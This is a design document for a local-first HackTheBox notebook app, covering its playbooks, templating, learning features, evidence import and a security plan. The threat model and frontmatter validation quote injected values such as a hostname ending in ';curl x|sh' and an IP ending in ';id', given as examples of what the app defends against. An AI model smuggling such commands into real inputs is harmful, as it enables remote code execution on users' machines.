# HTB Notepad — Design

A local-first, methodology-driven notebook for HackTheBox: guided enumeration, structured capture of findings, and a learning loop that improves your playbooks over time.

## 1. Decisions

| Area | Choice |
|---|---|
| Platform | Tauri v2 desktop app on the Windows host |
| UI | Svelte 5 + TypeScript |
| Editor | CodeMirror 6, Obsidian-style live preview |
| Backend | Thin Rust layer: file I/O, parsing, indexing, ingest |
| Storage | Markdown files are the source of truth; SQLite + FTS5 is a rebuildable index |
| Attack env | Parrot OS VM (default) or Kali VM on the same PC, chosen via environment profiles (§5.1) |
| Tool integration (v1) | Copy commands out, paste or import output back in. No command execution. |
| VM bridge | Optional shared-folder **inbox** for nmap XML and other output (hardened, see §6) |
| Other tools' output | Stored as inert evidence, not parsed; only hostnames are taken from dig output, after you confirm them (§5.17) |
| Playbooks | Seeded with common HTB methodology, editable as YAML |

## 2. Core concepts

- **Box:** one workspace per machine. Holds IP, domain, OS, difficulty, status and current phase.
- **Phases and milestones:** phases are what you're working on (`recon` → `enum` → `foothold` → `privesc` → `retro`). User and Root are milestones you tick off between them, each stamped with the time you got it. The tracker shows Recon · Enum · Foothold · ◆User · PrivEsc · ◆Root · Retro.
- **Variables:** `{{IP}}`, `{{DOMAIN}}`, `{{LHOST}}`, `{{WL_*}}` and so on, set once per box (LHOST and wordlists set globally).
- **Service cards:** one per open port, created from nmap import, each with the matching playbook attached.
- **Playbooks:** rule-triggered checklists of steps with copy-ready commands. Each step can be marked `todo`, `done`, `skipped` or `found`. Marking `found` prompts a short note that goes into the timeline.
- **Loot:** structured credentials, users, hashes, files and flags.
- **Timeline:** append-only, timestamped log (notes, pasted output, step results), including dead ends.
- **Techniques:** cross-box knowledge notes linked with `[[wikilinks]]`, with backlinks showing every box that used them.
- **Retrospective:** per-box template covering what worked, what wasted time and what was learned. Improvements feed back into the playbooks.

## 3. Architecture

```
┌──────────── Tauri app (Windows host) ────────────┐
│ UI (Svelte 5): editor, box dashboard, playbook   │
│ cards, loot panels, command palette (Ctrl+K)     │
├──────── IPC: narrow, typed Tauri commands ───────┤
│ Rust core                                        │
│  vault/    read/write md, atomic saves, watcher  │
│  index/    SQLite + FTS5, links, frontmatter     │
│  parse/    nmap XML/normal/grepable → services   │
│  playbook/ trigger rules + safe templating       │
│  ingest/   inbox quarantine → validate → import  │
└──────────────────────────────────────────────────┘
          ▲ clipboard / inbox (untrusted)
     Parrot / Kali VM
```

The frontend never touches the filesystem directly. Every operation goes through a small set of Rust commands.

## 4. Vault layout

```
vault/
  boxes/<Name>/
    box.md            frontmatter: ip, domain, os, difficulty, status, phase, vars
    timeline.md       append-only log
    loot.md           structured tables (frontmatter) + notes
    services/<port>-<svc>.md
    scans/            imported, sanitized scan files and tool output (evidence)
  techniques/*.md
  playbooks/*.yaml
  profiles/parrot.yaml, kali.yaml
  templates/*.md
  .index/index.db     cache (gitignored, rebuildable)
  .trash/             deleted boxes, notes and folders, kept until you empty it by hand
```

Saves are atomic: write to a temp file, fsync, then rename. Commands that change vault files run one at a time (a vault-wide write lock), because most of them read a note, change it and write it back.

**Deleting a box** (Delete in the box header, or Ctrl+K) asks "Are you sure?" first, with Cancel focused, so Enter or Esc never deletes. Then the box's whole folder moves to `.trash/<Name> <timestamp>` instead of being deleted, so it can be recovered by hand; that's the same folder Obsidian uses. Names starting with `.` are reserved, so the tree, the search index and every path the webview can name skip `.trash`. Nothing in the vault is removed outright; emptying the trash is up to you.

**Deleting a note or folder** works the same way: the same "Are you sure?" dialog, then the note or folder moves to `.trash/` (a note keeps its extension: `Test <timestamp>.md`). It's offered from the tree's hover icons (below), as Delete in the path bar of a note that isn't in a box, as Delete folder in the error bar of a box whose box.md can't be read, and as Ctrl+K "Delete note…" / "Delete folder…" for the open note and the selected folder. Two things can't be deleted this way, and Rust refuses them as well as the UI hiding the button:
- The fixed layout: `boxes`, `playbooks`, `profiles`, `techniques`, `templates` and `Welcome.md` at the top level. `paths.ts` lists them for the UI, and a test checks that list against `starter.rs`.
- A box's `box.md`. Deleting it would quietly turn the box into a plain folder; delete the box instead.

**The sidebar tree** starts with Welcome, then the Summary and Drill rows (below, and §5.11), then pins the rest of the fixed layout as sections, in this order: Boxes, Playbooks, Profiles, Techniques, Templates. Each section is its own bordered group, so it's clear where one ends and the next begins. Each has an icon and an item count, and none has hover actions. Everything else in the vault follows under "Your notes", which also sets the vault root as the folder new notes go into. Hovering a row there or below a section (or giving it keyboard focus) slides in its icons and shortens the name to make room:
- **Info** (boxes only): "<Box> at a glance", without opening the box. It shows time to user and root, timeline entries, findings and dead ends, and the techniques its notes link to. It also shows the playbooks it worked through (steps done, found and skipped, from box.md and its service notes), its services and its loot as counts. Loot values never leave Rust for this view: `box_usage` returns counts only, and a test checks the JSON for the values. Techniques, playbooks and services open their note when clicked.
- **Properties** (boxes only): opens the box and its Edit dialog. Renaming notes and folders comes with moving them.
- **Delete**: the "Are you sure?" dialog, then `.trash/` as above. A box deleted from the tree goes through `delete_entry` as a folder; the result is the same as the box header's Delete.

Two highlights mean two different things, so they use two greens. The **open note** (in the editor) is filled with a bright accent edge. The **selected folder** (where new notes and folders go) has only a darker `--accent-dim` edge, and its tooltip says so. Both greens come from the theme accent, so every theme keeps the distinction. Clicking a box opens and expands it; clicking the open, expanded box again collapses it.

Rows only report the action; `App.svelte` decides what it does. Section labels and icons are in `components/app/sections.ts`, and every icon is drawn by `components/common/Icon.svelte`.

**The Summary view** fills the main pane (the Summary row, or Ctrl+K "Summary"); opening any note leaves it. It replaced the Progress dialog. It shows:
- tiles: boxes, user and root owned, median and best time to user and root, leads and dead ends
- independence: steps solved cold vs with hints, and hints revealed per box over time once two boxes have data (§5.7)
- then the table of every box with its owned times; everything below sits under **More stats**, collapsed until you open it (remembered), so the headline reads first (§5.15)
- breakdowns by difficulty, OS and phase, every choice in its fixed order with zeros kept, so rows never move
- techniques linked from boxes (most used first) and the ones not linked yet
- playbooks used (boxes with marked steps, plus done/found/skipped)
- the steps marked found most often, and the services seen on the most boxes
- loot and timeline totals, as counts

All counting is in Rust: `summary.rs` rolls up each box's `box_usage`, and `summarize` is a pure function with its own tests. The view only lays it out. Each bar list is one series in the theme accent with the count printed beside it, so nothing is read from colour alone. It loads when opened and has a Refresh button.

### 4.1 box.md frontmatter (M1)

```yaml
---
type: box
name: Lame
ip: 10.10.10.3
domain: lame.htb
hosts: [dev.lame.htb]
os: linux            # linux | windows | other
difficulty: easy     # easy | medium | hard | insane | unknown
profile: parrot      # parrot | kali
phase: foothold      # recon | enum | foothold | privesc | retro
user_owned: 2026-11-08T02:19:26-05:00   # empty until owned
root_owned:
retired: false
created: 2026-11-08T02:19:25-05:00
vars:
  LPORT: 4444
---
```

- **Strict subset:** frontmatter is parsed by a strict YAML subset (`src-tauri/src/frontmatter.rs`): scalars, inline lists, and one-level maps or lists. Anchors, aliases, tags and multi-line strings are rejected, so YAML bombs aren't possible.
- **Validation on read:** every value is re-validated each time the file is read, so a bad hand edit (e.g. `ip: 10.10.10.3;id`) shows an error banner instead of reaching a command. Fixing the file clears it.
- **Hand edits are kept:** keys you add yourself survive app updates.
- **Templates:** the body comes from `templates/new-box.md` if the vault has one (placeholders `{{NAME}} {{IP}} {{DOMAIN}} {{OS}} {{DIFFICULTY}} {{DATE}}`), otherwise from a built-in template.

### 4.2 timeline.md (M1)

Append-only from the app; you can still edit it by hand. Each entry looks like this:

```
### 2026-11-08 02:19 · foothold · output

<text, or a code block for command/output>
```

- **Kinds:** `created`, `phase`, `milestone` (automatic) and `note`, `lead` (`finding` in timelines from before §5.14), `dead end`, `command`, `output` (quick log, Ctrl+L).
- **Pasted output:** stripped of ANSI/OSC escape sequences and control characters, and wrapped in a fence longer than any backtick run inside it, so it can't break out of the code block.

## 5. Playbooks (M2)

Playbooks are **markdown files** in `playbooks/`, so you can edit them in the app's own editor, and they stay readable in Obsidian. Each `## heading` is a step, written as a **question to answer**:

````markdown
---
type: playbook
id: web
services: [http, https]      # service playbooks match a service name...
ports: [80, 443, 8080]       # ...or a port
# phases: [privesc]          # phase playbooks match the box phase
# os: [linux]                # ...optionally narrowed by OS
---
# Web service

## Does the server respond differently to other hostnames?
why: Virtual hosts are common on HTB.
learn: [owasp-wstg, htb-academy]
hint: Does the site look the same by IP and by name?        # optional hint ladder (§5.6)

```bash
your own command, with {{IP}} {{DOMAIN}} {{PORT}} {{WL_DIRS}} ...
```
````

- **Steps start without commands.** The starter set (recon, enumeration, web, SMB, FTP, SSH, DNS, SNMP, Active Directory, databases, remote access, foothold, Linux and Windows privesc, retrospective) is questions, a short "why" and reference links only. When you answer a step, **+ Add the command you used** saves your command into that step's code block (only that block changes). Your playbooks grow into your own tested methodology.
- **Progress** (`done`, `skipped`, `found`) is stored in the note it applies to, under `steps:` in its frontmatter: the service note for service playbooks, `box.md` for phase playbooks. **Found something** also opens a prefilled timeline Finding.
- **References** (`learn:`) are ids from a built-in list (`src-tauri/src/references.rs`): HTB Academy, Nmap guide, HackTricks, OWASP WSTG, GTFOBins, LOLBAS, SecLists, CVE and NVD, plus **0xdf and IppSec writeups, which are offered only for boxes marked retired** (HTB rules). The app only ever opens URLs from that list, in the system browser. Unknown ids show as plain text.
- **Starter content** is written only where a file doesn't exist yet: on new vaults automatically, and for existing vaults via **Add starter playbooks** in the panel.

### 5.1 Templating

`{{NAME}}` variables come from, in increasing priority: the profile → box variables → built-ins (`IP`, `DOMAIN`, `HOSTS` (domain plus extra hosts), `BOX`, and on service notes `PORT`, `PROTO`, `SERVICE`).

- Built-ins from validated fields are inserted as-is.
- Other values are inserted as-is only if every character is shell-safe (`A-Za-z0-9_./:@%+=,-`). Otherwise they're **single-quoted**, and the panel says so.
- `{{!NAME}}` inserts raw, as the playbook author's explicit choice.
- Unset variables stay visible as `{{NAME}}` with a "Not set" warning, so a command is never silently half-filled.

### 5.2 Environment profiles (Parrot default, Kali supported)

`profiles/parrot.md` and `profiles/kali.md` hold the distro-specific variables (`LHOST`, `WL_DIRS`, `WL_SUBDOMAINS`, `WL_USERS`, `WL_PASSWORDS`, `INBOX`) in their frontmatter `vars:`. The box's `profile:` picks which one applies. Set `LHOST` to your `tun0` address after connecting to the VPN.

`HOSTS_CMD` is the command the box header's `/etc/hosts` chip copies. It's rendered with the box's validated `{{IP}}` and `{{HOSTS}}`. If a profile doesn't set it, the default is `echo '{{IP}} {{HOSTS}}' | sudo tee -a /etc/hosts`.

Following a `[[link]]` to a note that doesn't exist creates it in `techniques/` from `templates/technique.md` (`{{NAME}}` is the note name). Without that file, the new note is just a title. In an existing vault, run "Add missing starter files" from Ctrl+K to get the template. It only writes files that don't exist yet, so your edited profiles are kept; add `HOSTS_CMD` to them by hand if you want to change the default.

Later: per-tool fallbacks and a copy-paste "verify environment" check (deferred from the original plan).

## 5.3 Knowledge: search, links, loot (M3)

- **Search (Ctrl+K):** one palette for note names, commands and full-text matches.
  - Full text comes from SQLite FTS5 in `.index/index.db`. It's a cache: delete it any time and it rebuilds. It updates incrementally (only notes whose mtime or size changed are re-read) and re-syncs before queries, so edits made in Obsidian are picked up too.
  - What you type is turned into quoted prefix terms, so FTS syntax in a query can't do anything. Every query is parameterised.
  - `loot.md` is indexed by title only, so search snippets and backlink context never show secrets.
- **Wikilinks:**
  - **Ctrl+click** (or Ctrl+Enter) follows `[[Name]]`, `[[folder/Name]]`, `[[Name#heading|alias]]`.
  - A link to a note that doesn't exist yet creates `techniques/Name.md` from a short template.
  - Typing `[[` offers note names.
  - The side panel lists every note that links to the open note, grouped by box. A technique note shows which boxes used it.
- **Loot:** `loot.md` stays plain markdown (Credentials and Hashes tables, a Users list, Flags lines). The app rewrites only those blocks and keeps any other text.
  - The **Loot tab opens a masked view**: secrets show as dots until you click them, with copy buttons. The raw markdown (unmasked) is one click away.
  - Saving a user or root flag ticks that milestone. The flag value itself is never written to the timeline.

## 5.4 Learning loop (M4)

- **Retrospective:** moving a box to the **Retro** phase creates `retro.md` once, from `templates/retrospective.md` or the built-in template. It's pre-filled with the start date, time to user and root, the number of findings and dead ends logged, and the services found. It appears as a Retro tab, alongside the Retrospective playbook in the side panel.
- **Progress (▤ in the sidebar, or "Progress" in Ctrl+K):**
  - Totals for boxes, user and root owned, and techniques used.
  - A table of boxes with phase and time to user/root.
  - Technique usage: how many boxes link to each `techniques/` note (from the link index), plus techniques not linked from any box yet.
- **Writeup export (⇪ Export):**
  - Only for boxes marked **retired**, and marking one retired requires ticking an explicit "I've checked it's retired on HTB" box.
  - Includes the box notes and optionally service notes, the retrospective and the timeline. Frontmatter is dropped, wikilinks become plain text, and empty template sections are removed.
  - `loot.md` is never included. Every loot value (passwords, hashes, cracked values, flags) is replaced with `[REDACTED]`: values of 4+ characters wherever they appear, 3-character values as whole words. Shorter ones are listed as a warning.
  - Secret-shaped text is redacted even if it isn't in the loot: private-key blocks, crypt/Kerberos hashes (`$6$…`, `$krb5tgs$…`), NetNTLM responses, and 32/40/64/128-character hex (flags, MD5/NTLM, SHA).
  - The preview shows what kinds were redacted and lists lines that still look like `password: value`, so you can check them before publishing.
  - The preview shows the redaction count. Saving uses a native Save dialog in Rust; the webview still has no file-write access.

## 5.5 Effects and themes (M5)

Everything here is a separate layer in `src/lib/components/fx/`. You can turn it off, and nothing runs while idle: each animation is finite, its timers and `requestAnimationFrame` loop are cleared when it ends, and the overlay is removed from the DOM.

- **Settings (⚙ in the sidebar, Ctrl+, or "Settings" in Ctrl+K):**
  - Theme, effects on/off, boot screen and static CRT scanlines.
  - Stored in the webview's `localStorage` as per-computer UI preferences, never in the vault. Bad or missing values fall back to the defaults.
- **Themes:** Lime (default), Teal, Cobalt and Amber CRT. Themes only override CSS variables on `:root[data-theme]`; derived colours use `color-mix()` from `--accent`. The theme is applied before the first paint.
- **Flag capture:** when User or Root flips to owned on the open box (header click, a flag saved in loot, or a hand edit of `box.md`), the title decrypts out of random glyphs, glitches once, and for root a PWNED stamp lands. It lasts about 2.5 s, never takes focus or blocks clicks, and Esc dismisses it. Screen readers get a single status message. It is a manual popover, so it plays in the browser's top layer, over any open dialog (the Settings preview buttons live in one). No z-index can draw above a modal `<dialog>`.
- **PWNED stamp:** a static stamp in the box header of rooted boxes, while effects are on.
- **Boot screen:** a short terminal sequence shown over the app while it loads. It doesn't delay start-up by more than about 1 s (capped at 2.5 s), and any key or click skips it.
- **Reduced motion:** if Windows asks for reduced motion (Animation effects off), animations are skipped and the global CSS rule disables transitions. Themes and the static stamp still apply. **Play effects anyway** in Settings is an explicit opt-in that overrides this.

## 5.6 Learning layer: the hint ladder (M6)

The first piece of the learning layer: getting unstuck without leaving the app, and leaving a count behind that shows whether you need less help over time.

- **Format:** up to three `hint:` lines under a step's `##` heading, in ladder order: a reorienting question, a direction (the technique, no command), then the concept and tool name. Hints are capped at 300 characters each; a `hint:` line inside the command block is part of the command. Steps without hints work exactly as before.
- **The ladder:** rungs are the step's hints plus your saved command, if it has one, as the last rung. While a step is todo, the panel shows only revealed rungs and a "Stuck? Show hint N of M" button; your command (and its Edit button) stays hidden until it's revealed. Once a step is done, found or skipped, everything shows and nothing more is counted; the step says "Solved without hints" or "Needed N of M hints".
- **The rule lives in Rust** (`playbook/guide.rs`, `step_view`): unrevealed hints and a locked command are never sent to the webview, so the UI can't show a rung early.
- **Counting:** `reveal_hint` records the highest rung revealed under `hints:` in the same note as the step's state (`steps:`), e.g. `hints: { web_what-is-the-site-built-with-and-which-versions: 2 }`. Rungs only go up, one at a time, so the count stays an honest record. Hand-edited values are clamped to the step's rungs, and anything that isn't a number is ignored. Markdown stays the source of truth; nothing new is stored elsewhere. The independence metric (§5.7) reads this.
- **Content rule:** starter hints are nudges, never payloads: tool names but no commands, flags or `{{VARS}}`. A test checks every starter step (except the Retrospective's) has a full three-rung ladder and nothing command-like.
- **Existing vaults:** starter files are only written where none exists, so **Add starter hints to your playbooks** (Ctrl+K) inserts the starter `hint:` lines into your existing playbooks, matched by playbook id and step id. It only touches steps with no hints of their own, only inserts lines (a property test checks every original line survives byte for byte, in order), keeps the file's line endings (CRLF stays CRLF), and running it again changes nothing.
- **Known edge:** if you save a command on a step after revealing all its hints, the new command becomes one more locked rung until you reveal it or finish the step.

## 5.7 Learning layer: the independence metric (M6)

The second piece: a visible answer to "am I needing less help?", built only from what the hint ladder (§5.6) already records.

- **What counts:** a step with a hint ladder that you finished (done or found) is **solved cold** if you revealed no rung and **needed hints** if you revealed one or more. Steps without hints never offered help, so they aren't counted either way; skipped steps aren't solved. **Hints revealed** counts every rung you looked at, finished or not, because a rung seen is help taken. Revealed counts are clamped to the step's current rungs, like the guide does.
- **Where it's counted:** `playbook/usage.rs` adds `cold`, `hinted` and `hints` to each playbook's usage per box (reading `steps:` and `hints:` from box.md and the service notes); `summary/independence.rs` (pure) sums them per box and vault-wide. Nothing new is stored and no IPC command was added: it rides on `vault_summary`.
- **The trend:** the Summary's Independence section shows the totals and one column per box of hints revealed, oldest box first by creation time (compared as instants, so mixed UTC offsets order correctly; boxes without a readable time go last). Boxes with no ladder activity are left out. One series in the accent colour, every value printed, a tooltip per column.

## 5.8 Learning layer: the coverage panel (M6)

The third piece: when you're stuck, "found nothing" usually means "haven't enumerated everything yet". The side panel's **Not tried** tab shows the gap for the whole box, whatever note is open.

- **Services:** every service in port order with how many of its matching playbook steps are still todo (click the count for the questions), **no playbook** when none matches, or **all tried**. Clicking a service opens its note.
- **Phases so far:** Recon up to the box's current phase (later phases aren't due yet), each with its phase playbooks' untried steps. An earlier phase with playbooks where no step was marked is flagged **skipped**.
- **What counts as tried:** any state but todo. Skipped counts as tried (you decided it doesn't apply); revealing a hint alone doesn't.
- **Where it lives:** `playbook/coverage.rs` reads step progress already stored (service notes and box.md); nothing new is stored. It rides on the guide response (`get_guide` gains `coverage`), so it refreshes whenever the guide does (note change, step state, hint reveal, box edit) with no new IPC command. Which playbooks apply to a service or phase is one rule on `Playbook` (`applies_to_service`, `applies_to_phase`), shared with the guide.
- **Untrusted data:** service names come from scans and are shown as plain text only. The panel's open/closed state is a per-viewer preference in localStorage, not vault data.

## 5.9 Adding a service without a scan

Not every service comes from nmap: a port found by hand, a UDP service the scan skipped, something behind a proxy. **＋ Service** in the box header (or Ctrl+K "Add a service") opens a searchable list of common services.

- **The list** (`src/lib/core/services.ts`) uses nmap's service names, so the playbooks that match a scanned service match a hand-added one too; a test checks every name a starter playbook matches can be picked. Search matches name, port or description (`smb`, `445`, `database`), exact matches first. The form under the list is exactly what gets added: pick a row, change the port if it runs somewhere unusual, or type a port and name that isn't listed. Ports the box already has are marked.
- **The note** (`services::add`, command `add_service`) is the same one an import creates (no banner), plus a timeline entry. Input is cleaned exactly like scan input (name lowercased to `[a-z0-9_-]`, protocol tcp/udp/sctp, port 1 to 65535), so a name can't reach outside the services folder. A port/protocol that already has a note is refused, never overwritten; a later scan of that port updates the note as usual.

## 5.10 Learning layer: retrospective lessons into playbooks (M6)

The retrospective's **Playbook changes** section is where a box's lessons go; promoting one used to be copy-paste, so it rarely happened. With `retro.md` open, the side panel's **Lessons** tab lists each list item under that heading with **+ Add to playbook**: pick a playbook, then add it as **a new step** (appended at the end, with `why: From the <box> retrospective.`) or as **a hint on** one of its steps (after its existing hints; steps whose ladder is full aren't offered).

- **What's a lesson:** `-`, `*`, `+` or numbered list items under `## Playbook changes`, cleaned to one line (at most 200 characters). Prose there is the template's prompt, not a lesson; code blocks and other sections are ignored (`boxes::playbook_changes`, pure).
- **Already added** is worked out, not stored: a lesson that matches (ignoring case) a step question or hint in any playbook shows "✓ In <playbook>" and can't be added again. retro.md is never edited.
- **Writing:** `playbook/promote.rs` (commands `retro_lessons`, `promote_lesson`) only accepts text that is a lesson in that box's retro.md, and only inserts lines. Inserting keeps every existing byte and the file's line endings (`playbook/lines.rs`, shared with adding starter hints).

## 5.11 Learning layer: recall drills (M6)

Patterns get reused across boxes but rediscovered each time. The **Drill** view (sidebar row under Summary, or Ctrl+K "Drill") runs short spaced-recall sessions, about five minutes between boxes.

- **Two decks.** *Ports & services* is built in (`drills/ports.rs`): a port on the front; the service, a first move and the security control it maps to on the back. First moves are nudges, never commands (a test applies the starter-hint content rule), and controls are NIST SP 800-53 Rev. 5 IDs with their names and one line on why. *My techniques* is your `techniques/` notes: the note's title on the front, its "What it is" and "When to use it" sections on the back (plain text, capped; other sections such as "How I used it" stay out). Notes still empty from the template aren't cards; the view says how many.
- **A session** is the cards due today (longest overdue first), then up to 8 new ones, at most 20. You recall, show the answer (Space), and grade it 1 to 4: **Again** (back today, and once more this session), **Hard** (same gap, at least a day), **Good** (double), **Easy** (triple, at least four days), capped at 180 days. The rule is `schedule::next_interval`, pure and tested.
- **The schedule** is the only thing written: `drills.md` at the vault root, created on the first grade, with `cards: { port-445-tcp: "2026-12-03 4" }` (due date and interval) in its frontmatter. It's an ordinary note: delete a line to reset a card, and anything you write in its body is kept. Unreadable entries make that card new again. Only cards that exist in a deck can be graded, so it never gains stray entries.
- **Commands:** `drill_overview`, `drill_session`, `grade_card` (`commands/drills.rs`). Today's date is passed in from the clock, so every rule is tested with fixed dates.

## 5.12 Learning layer: the findings lens (M6)

Every technique you use on a box is also an audit finding someone would write up. The lens makes that link explicit, so each box doubles as a short pentest report.

- **Mapping:** a technique note can say which finding it represents with three optional frontmatter fields: `finding:` (one line, at most 120 characters), `control:` (free text such as `IA-5 Authenticator Management`, so NIST, ISO 27001 or CIS references all work; at most 60) and `severity:` (critical, high, medium, low or info; anything else is unrated). New technique notes get the empty fields from `templates/technique.md`.
- **In the Findings tab** (§5.14), a mapped technique the box links to is offered as a suggestion. Techniques linked but not mapped are listed under "Techniques without a finding" with **Map**. The form writes only those three fields into the technique note (`findings::set_mapping`, command `set_finding`); clearing the finding clears all three. Only notes directly in `techniques/` can be mapped.
- **Where it lives:** `findings/mapping.rs`. The severity list is in `schema.ts` and checked by `schema_matches_frontend`.

## 5.13 The Welcome page

`Welcome.md` is the getting-started page: the five steps of working a box and where each feature lives. It's written once, when a vault is created. Ctrl+K **Replace the Welcome page with the latest version** (`starter::refresh_welcome`, command `refresh_welcome`) brings an existing vault up to date: the old page moves to `.trash/` first, so anything you wrote there is kept, and nothing happens if it's already the latest.

## 5.14 Logging findings (refining §5.12)

"Finding" used to mean three things: a quick-log entry, a step marked found, and the Findings tab. Now it means only a report finding, and you can add one directly.

- **Leads:** the quick log's "Finding" entry is now **Lead** ("a clue worth following"). Timelines written before keep their `· finding` headings and still count as leads (`boxes::is_lead`); the retro template's `{{LEADS}}` (and the old `{{FINDINGS}}`) is the number of leads.
- **The report** is the box's own `findings.md`, one `## Title` section per finding with optional `severity:`, `control:`, `technique: [[Name]]` and `source:` lines under the heading and your evidence after them. It's an ordinary note you can edit by hand. The Findings tab shows it in file order with **+ Add finding**, **Edit** and **Delete**; saving or deleting changes only that finding's lines (`lines::splice_lines`). Input is cleaned like every other note field; a line of evidence that would read as a heading is escaped so it can't split the section, and a code block left open by hand is closed before a new finding is appended (found by a property test).
- **Ready to report:** suggestions from what you already recorded, each added in one click with the form prefilled: your **leads** (newest first, up to 10), **steps marked found**, and **techniques** you linked whose notes say which finding they are (§5.12). A suggestion disappears once a finding comes from it (`source: lead <time>`, `source: step <key>`, or the same technique). **Report as a finding** on a found step in the guide opens the form directly. Techniques you linked without a mapping are under "Techniques without a finding", collapsed.
- **Copy report** copies the report as markdown, most severe first, with each finding's control, technique and your evidence. It never quotes other notes.
- **Commands:** `box_findings`, `save_finding`, `delete_finding` (and `set_finding` for technique mappings), in `findings.rs` and `findings/` (`report.rs`, `mapping.rs`).

## 5.15 Calmer screens

The box view and the Summary used to show everything at once. Now each shows what you need for the moment, and the rest is one click away.

- **Box header:** **Import scan**, **Log** and **Guide** stay as buttons; **Add a service**, **Edit box details**, **Export writeup** and **Delete box…** are in the **⋯** menu (`common/Menu.svelte`: Esc, a click outside or choosing an item closes it; arrow keys move between items).
- **Side panel tabs** (`box/SideTabs.svelte`): **Guide** (steps to do on this note), **Not tried** (untried steps on the box), **Lessons** (only while the retro is open; lessons not yet added) and **Links** (only when notes link here), one at a time, each with its count. The last tab is remembered per viewer (localStorage); if it isn't offered on a note, the Guide shows. Notes outside a box just show their links, as before.
- **Guide:** only the playbook you're in is expanded: the one with the open step, else one you've started and not finished, else the first with steps to do. The others show their title, progress and a thin progress bar; the arrow opens or closes any of them (until you open another note).
- **Summary:** headline tiles, the independence line and the boxes table first; breakdowns, techniques, playbooks, steps, services and loot under **More stats**.

## 5.16 Easy to start, rewarding to come back to

- **Getting started:** with `Welcome.md` open, a checklist sits above the page: create a box, import a scan, work through a guide step, log a lead, add a finding, write a retrospective, do a drill. Each ticks itself off as soon as the vault shows you did it (`getting_started.rs`, command `getting_started`; nothing is stored). Once everything is done you can hide it (remembered per viewer).
- **Drill streak:** grading a card also records the day under `days:` in `drills.md` (the last 60). The Drill view shows how many days in a row you've drilled, while effects are on; the streak survives until a whole day is missed (`schedule::streak`, pure).
- **Drill badge:** the sidebar's Drill row shows how many reviewed cards are due (`Drill.due`), refreshed when a vault opens and when the main view changes.
- **First finding:** adding the first finding to a box's report shows a short message, animated only when effects are on and motion is allowed.
- **Shortcut sheet:** **?** (anywhere you aren't typing) or Ctrl+K "Keyboard shortcuts" lists every shortcut, grouped by where it works. The sheet and the key handler read the same table (`app/shortcuts.ts`), and a test checks every app action has a key and no key does two things.

## 5.17 Other tool output as evidence

nmap is the only tool the app parses into services. Output from everything else (dig, gobuster, ffuf, enum4linux, smbclient, nikto…) comes in as **evidence**: kept verbatim and inert, filed against a note, and never interpreted.

- **Decision: one generic path, not a parser per tool.** Every parser reads attacker-influenced text and needs its own validation, fuzz target and tests (§6.3). Evidence needs none of that: the output is cleaned like pasted output and stored in a code block. It works for any tool, including ones nobody has thought of yet.
- **Import dialog:** an explicit toggle at the top picks **nmap scan** or **Other tool output**; nothing is guessed. Both modes take a paste or an inbox file, and both preview before anything is written.
- **The preview** shows the line count, the size, the first 30 lines as plain text, a **tool** label (a short name such as `gobuster`, prefilled as `dig` when the output has dig's banner) and the **target note**: the box itself or one of its service notes.
- **What's written** when you confirm:
  - the output in its own note, `scans/<time>-<tool>.md`, like raw nmap output: a heading, where it came from, and the output in a fence longer than any backtick run inside it (`markdown::fenced`), so it can't break out of the block
  - one line under an `## Evidence` heading in the target note, linking to it (the heading is added at the end if the note has none, after closing any code block left open by hand)
  - a timeline entry of kind `evidence`
  - output too large for one note (10 MB) is refused rather than cut
- **Inbox:** the same snapshot rule as nmap (§6.2). The file previewed is the file stored, and it's deleted from the inbox afterwards. `.log` files are now accepted along with `.txt`.
- **One extractor: hostnames from DNS records.** Lines shaped like dig answers (`name [ttl] [class] TYPE data`, such as AXFR output) are read for names: the owner, and the target of CNAME, NS, MX, SRV and PTR records. The preview lists them as **suggested hosts** (and the SOA's zone as the **domain**, when the box has none), each with a checkbox. Rules:
  - every name goes through `validate::hostname`; wildcards, `_service` labels and `.arpa` names are dropped
  - with a domain, only names under it are offered; names the box already has aren't offered again
  - nothing is added unless you tick it, and Rust re-derives the suggestions from the same text when you confirm, so only names it offered can be added
- **Commands:** `preview_evidence`, `add_evidence`, `preview_inbox_evidence`, `add_inbox_evidence` in `commands/evidence.rs`; the feature is `evidence.rs` and `evidence/` (`note.rs` for the stored note and the link, `dns.rs` for the extractor, `store.rs` for writing).

## 6. Security plan

### 6.1 Threat model

The attack VM (Parrot or Kali) talks to hostile networks: HTB targets, and other players on shared VPN labs who can reach your tun0 IP. Assume the VM **may be compromised**, and treat **everything that originates there as untrusted**. That includes scan output (attacker-controlled banners, hostnames, HTTP titles), pasted text and inbox files.

Assets to protect: the Windows host, the vault's integrity, and the app's IPC (a script running in the webview could call backend commands).

Primary risks:
1. Bridge abuse: the VM writes malicious files into the host (path traversal, symlinks, oversized files, executables).
2. Parser attacks: XXE, entity expansion ("billion laughs"), deeply nested XML.
3. Stored XSS: banner or markdown content executes script in the webview and then calls IPC.
4. Command injection via templating: a malicious hostname such as `a.htb;curl x|sh` gets substituted into a command you paste into your terminal.
5. Terminal/clipboard tricks: ANSI escape sequences, bidi/zero-width Unicode hiding what a command really does.
6. Supply chain: compromised npm or cargo dependencies.
7. Data exposure: loot and writeups leaking through sync or git. HTB rules also forbid publishing writeups for active machines.

### 6.2 VM ↔ host bridge (shared-folder inbox)

- **Dedicated inbox only.** Share a single empty folder (e.g. `E:\HTB-Inbox`). Never share the vault, a drive or your user profile.
- **VM mount options (Parrot and Kali):** mount only the inbox at `/mnt/htb-inbox` with `noexec,nosuid,nodev`. Don't use VirtualBox auto-mount, which mounts under `/media/sf_*` with default options. Disable drag-and-drop.
  - VirtualBox: `sudo mount -t vboxsf -o noexec,nosuid,nodev,uid=$(id -u),gid=$(id -g) htb-inbox /mnt/htb-inbox`
  - VMware: `sudo vmhgfs-fuse .host:/htb-inbox /mnt/htb-inbox -o noexec,nosuid,nodev,allow_other`
  - Parrot ships with AppArmor enabled. Optionally confine tools that write to the inbox, and keep it out of firejail-whitelisted home paths.
- **Clipboard:** bidirectional is needed for the copy/paste workflow, but only the user's explicit actions move data. The app never reads the clipboard on its own.
- **Ingest pipeline (Rust, `ingest/`):**
  1. The watcher sees a new file. It debounces and waits until the size is stable.
  2. Reject symlinks, junctions, reparse points, hard links (link count > 1), directories and alternate data streams.
  3. Canonicalize the path and verify it is still inside the inbox root.
  4. Allowlist extensions (`.xml .nmap .gnmap .txt .log`), check magic and content (UTF-8 text only), and cap the size (e.g. 20 MB). Files from other tools come in through the same steps as evidence (§5.17).
  5. Open without following reparse points (`FILE_FLAG_OPEN_REPARSE_POINT`), re-check the open handle, and read the file **once into memory** (size-capped, UTF-8 only). The previewed snapshot is exactly what gets imported, so the VM can't swap the file between preview and import.
